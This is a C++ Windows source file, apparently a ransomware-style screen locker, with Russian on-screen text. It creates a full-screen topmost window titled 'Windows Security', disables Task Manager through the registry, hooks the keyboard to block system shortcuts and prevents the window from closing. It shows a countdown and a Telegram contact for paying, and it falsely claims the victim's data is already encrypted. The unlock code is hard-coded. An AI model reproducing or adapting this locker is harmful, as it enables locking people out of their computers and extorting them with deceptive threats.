#include <windows.h>
#include <string>
#include <cwchar>
#include <vector>

HWND hMainWnd, hEdit, hLabel, hTimerLabel, hBtn, hInfo1, hInfo2;
int secondsLeft = 7200;
bool unlocked = false;
bool showIntro = true;
int introStep = 0; 
HBRUSH hBgBrush;
HHOOK hKeyboardHook;

const wchar_t* introText[] = {
    L"> Инициализация протокола...",
    L"> Обход систем защиты... [OK]",
    L"> Шифрование данных пользователя...",
    L"> _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _",
    L"> W A R N I N G : SYSTEM LOCKED"
};

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) return 1;
            if (pKey->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void DisableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void EnableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        hLabel = CreateWindowW(L"STATIC", L"Ваш виндовс был заблокирован !", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo1 = CreateWindowW(L"STATIC", L"Пишите в телеграм @lolpopsqueen", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo2 = CreateWindowW(L"STATIC", L"Попытки обхода не работают, ваши данные уже зашифрованы.", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hTimerLabel = CreateWindowW(L"STATIC", L"Осталось: 02:00:00", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        
        hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_BORDER | ES_PASSWORD | ES_CENTER, 0, 0, 0, 0, hwnd, (HMENU)2, NULL, NULL);
        hBtn = CreateWindowW(L"BUTTON", L"Разблокировать", WS_CHILD | BS_PUSHBUTTON, 0, 0, 0, 0, hwnd, (HMENU)1, NULL, NULL);

        HFONT hFontBig = CreateFontW(40, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
        HFONT hFontMid = CreateFontW(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
        HFONT hFontSmall = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");

        SendMessage(hLabel, WM_SETFONT, (WPARAM)hFontBig, TRUE);
        SendMessage(hInfo1, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hInfo2, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hTimerLabel, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hBtn, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        
        DisableTaskManager();
        hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

        SetTimer(hwnd, 1, 1000, NULL); 
        SetTimer(hwnd, 3, 1000, NULL); 
        break;
    }
    case WM_SIZE: {
        int w = LOWORD(lParam), h = HIWORD(lParam);
        SetWindowPos(hLabel, NULL, 0, h/2 - 200, w, 60, SWP_NOZORDER);
        SetWindowPos(hInfo1, NULL, 0, h/2 - 130, w, 30, SWP_NOZORDER);
        SetWindowPos(hInfo2, NULL, 0, h/2 - 90, w, 30, SWP_NOZORDER);
        SetWindowPos(hTimerLabel, NULL, 0, h/2 + 40, w, 30, SWP_NOZORDER);
        SetWindowPos(hEdit, NULL, w/2 - 200, h/2 + 90, 400, 40, SWP_NOZORDER);
        SetWindowPos(hBtn, NULL, w/2 - 100, h/2 + 150, 200, 50, SWP_NOZORDER);
        break;
    }
    case WM_TIMER: {
        if (wParam == 1 && secondsLeft > 0 && !showIntro) {
            secondsLeft--;
            int h = secondsLeft / 3600, m = (secondsLeft % 3600) / 60, s = secondsLeft % 60;
            wchar_t buf[64];
            swprintf_s(buf, 64, L"Осталось: %02d:%02d:%02d", h, m, s);
            SetWindowTextW(hTimerLabel, buf);
        }
        if (wParam == 3 && showIntro) {
            introStep++;
            if (introStep >= 5) {
                KillTimer(hwnd, 3);
                showIntro = false;
                ShowWindow(hLabel, SW_SHOW);
                ShowWindow(hInfo1, SW_SHOW);
                ShowWindow(hInfo2, SW_SHOW);
                ShowWindow(hTimerLabel, SW_SHOW);
                ShowWindow(hEdit, SW_SHOW);
                ShowWindow(hBtn, SW_SHOW);
                SetFocus(hEdit); 
            }
            InvalidateRect(hwnd, NULL, TRUE); 
        }
        break;
    }
    case WM_CTLCOLORSTATIC: {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkColor(hdc, RGB(10, 15, 25));
        return (LRESULT)hBgBrush;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect;
        GetClientRect(hwnd, &rect);
        
        if (showIntro) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            SetTextColor(hdc, RGB(0, 255, 0)); 
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontIntro = CreateFontW(30, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontIntro);
            
            int startY = rect.bottom / 2 - 100;
            for (int i = 0; i <= introStep; i++) {
                if (i < 5) {
                    RECT textRect = { rect.right / 2 - 300, startY + (i * 40), rect.right / 2 + 300, startY + (i * 40) + 40 };
                    DrawTextW(hdc, introText[i], -1, &textRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                }
            }
            DeleteObject(hFontIntro);
        } else {
            FillRect(hdc, &rect, hBgBrush);
            
            HPEN hPen = CreatePen(PS_SOLID, 1, RGB(150, 0, 0));
            SelectObject(hdc, hPen);
            for (int i = 0; i < rect.bottom; i += 4) {
                MoveToEx(hdc, 0, i, NULL); LineTo(hdc, rect.right, i);
            }
            DeleteObject(hPen);
            
            static int pulse = 0;
            pulse = (pulse + 5) % 255;
            HPEN hBorder = CreatePen(PS_SOLID, 5, RGB(150 + (pulse/2), 0, 0));
            SelectObject(hdc, hBorder);
            SelectObject(hdc, GetStockObject(NULL_BRUSH));
            Rectangle(hdc, 20, 20, rect.right - 20, rect.bottom - 20);
            DeleteObject(hBorder);

            SetTextColor(hdc, RGB(255, 255, 255));
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontLock = CreateFontW(20, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontLock);
            RECT textRect = { 0, rect.bottom - 60, rect.right, rect.bottom - 20 };
            DrawTextW(hdc, L"> ENTER PASSWORD AND PRESS ENTER <", -1, &textRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            DeleteObject(hFontLock);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hLabel, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
                SetTimer(hwnd, 2, 500, NULL);
            }
        }
        break;
    }
    case WM_KEYDOWN: {
        if (wParam == VK_RETURN) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hLabel, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
                SetTimer(hwnd, 2, 500, NULL);
            }
            return 0;
        }
        if (wParam == VK_ESCAPE) return 0;
        if (wParam == VK_F4 && (GetKeyState(VK_MENU) & 0x8000)) return 0;
        break;
    }
    case WM_CLOSE: {
        if (!unlocked) return 0;
        break;
    }
    case WM_DESTROY: {
        EnableTaskManager();
        UnhookWindowsHookEx(hKeyboardHook);
        PostQuitMessage(0);
        break;
    }
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    hBgBrush = CreateSolidBrush(RGB(10, 15, 25));
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = hBgBrush;
    wc.lpszClassName = L"LockWindow";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW); // Загружаем стандартный курсор
    RegisterClassW(&wc);

    hMainWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"LockWindow", L"Windows Security",
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL
    );

    BlockInput(TRUE);
    // Убран вызов ShowCursor(FALSE), курсор остается видимым

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
